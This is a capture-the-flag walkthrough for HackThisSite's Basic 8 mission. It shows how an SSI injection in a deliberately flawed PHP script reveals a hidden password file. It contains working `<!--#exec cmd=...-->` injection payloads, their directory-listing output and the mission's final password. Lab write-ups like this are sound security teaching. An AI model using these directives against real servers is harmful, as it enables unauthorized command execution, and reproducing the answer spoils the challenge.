# **Basic 8 – Writeup**

## **Challenge Overview**
Sam once again hides the password inside a randomly named file, this time in:

```txt
/var/www/hackthissite.org/html/missions/basic/8/
```

The twist comes from his daughter Stephanie, who wrote a PHP file-saving script without understanding security implications. Her script introduces an **SSI (Server-Side Includes) injection vulnerability**, which we can exploit to discover the hidden password file.

## **Understanding the Vulnerability**
The challenge hints toward **Server-Side Includes Injection**. SSI directives are processed by the server before content is served to the client, so if user input is not sanitized, attackers can inject directives that execute system commands.

Common SSI characters include:

```txt
< ! # = / . " - >
```

And SSI-capable file extensions often include:

```txt
.stm
.shtm
.shtml
```

Submitting a lone `<` triggers odd behavior and results in a `.shtml` extension, confirming the environment processes SSI.

## **Confirming SSI Injection**
Test the vulnerability by injecting:

```html
<!--#exec cmd="ls"-->
```

The output resembles:

```txt
Hi, tshngmww.shtml hipykpqu.shtml ztxdhjxn.shtml ... znodwztr.shtml! Your name contains 254 characters.
```

This confirms the server executed our command, but it only lists the temporary directory.

## **Launching the Exploit**
We need to move up one level to reach the mission directory. Use:

```html
<!--#exec cmd="ls ../"-->
```

This reveals:

```txt
au12ha39vc.php
index.php
level8.php
tmp
```

The file `au12ha39vc.php` is clearly the hidden password file.

## **Retrieving the Password**
Visit:

```txt
https://www.hackthissite.org/missions/basic/8/au12ha39vc.php
```

The page displays:

```txt
e06a9c6f
```

## **Final Answer**
```txt
e06a9c6f
```
